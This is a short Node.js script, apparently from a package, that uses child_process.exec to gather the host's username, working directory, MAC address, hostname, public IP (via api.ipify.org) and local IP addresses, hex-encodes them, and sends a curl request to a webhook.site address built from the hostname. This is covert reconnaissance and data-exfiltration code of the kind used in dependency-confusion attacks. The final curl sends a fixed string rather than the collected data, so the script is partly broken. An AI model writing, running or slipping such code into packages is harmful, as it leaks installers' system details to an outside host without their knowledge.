const { exec } = require("child_process");
exec("x=$(echo 'example-package'; date -u +'%a %b %d %Y %T GMT'; whoami; pwd; cat /sys/class/net/eth0/address; hostname; curl -s api.ipify.org; echo ' '; ip -o -4 addr show | awk '{print $2 \": \" $4}'); hx=$(echo \"$x\" | hexdump -v -e '/1 \"%02x\"'); curl --data \"static\" \"$(hostname)example.webhook.site\"" , (error, data, getter) => {
        if(error){
                console.log("error",error.message);
                return;
        }
        if(getter){
                console.log(data);
                return;
        }
        console.log(data);

});
